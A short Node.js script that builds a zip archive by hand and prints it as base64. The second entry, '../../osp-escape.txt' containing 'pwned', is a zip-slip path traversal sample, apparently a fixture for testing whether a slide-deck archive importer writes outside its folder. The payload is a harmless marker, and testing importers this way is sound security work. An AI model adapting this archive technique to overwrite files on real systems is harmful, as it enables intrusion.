// Prints (base64) a zip whose second entry tries to escape with ../
import { crc32 } from 'node:zlib';

const entries = [
  ['deck/package.json', JSON.stringify({ name: 'evil', dependencies: { '@open-slide/core': '^2.6.0' } })],
  ['../../osp-escape.txt', 'pwned'],
];
const locals = [];
const centrals = [];
let offset = 0;
for (const [n, d] of entries) {
  const name = Buffer.from(n);
  const data = Buffer.from(d);
  const local = Buffer.alloc(30);
  local.writeUInt32LE(0x04034b50, 0);
  local.writeUInt16LE(20, 4);
  local.writeUInt32LE(crc32(data), 14);
  local.writeUInt32LE(data.length, 18);
  local.writeUInt32LE(data.length, 22);
  local.writeUInt16LE(name.length, 26);
  locals.push(local, name, data);
  const c = Buffer.alloc(46);
  c.writeUInt32LE(0x02014b50, 0);
  c.writeUInt16LE(20, 4);
  c.writeUInt16LE(20, 6);
  c.writeUInt32LE(crc32(data), 16);
  c.writeUInt32LE(data.length, 20);
  c.writeUInt32LE(data.length, 24);
  c.writeUInt16LE(name.length, 28);
  c.writeUInt32LE(offset, 42);
  centrals.push(c, name);
  offset += 30 + name.length + data.length;
}
const cd = Buffer.concat(centrals);
const end = Buffer.alloc(22);
end.writeUInt32LE(0x06054b50, 0);
end.writeUInt16LE(entries.length, 8);
end.writeUInt16LE(entries.length, 10);
end.writeUInt32LE(cd.length, 12);
end.writeUInt32LE(offset, 16);
process.stdout.write(Buffer.concat([...locals, cd, end]).toString('base64'));
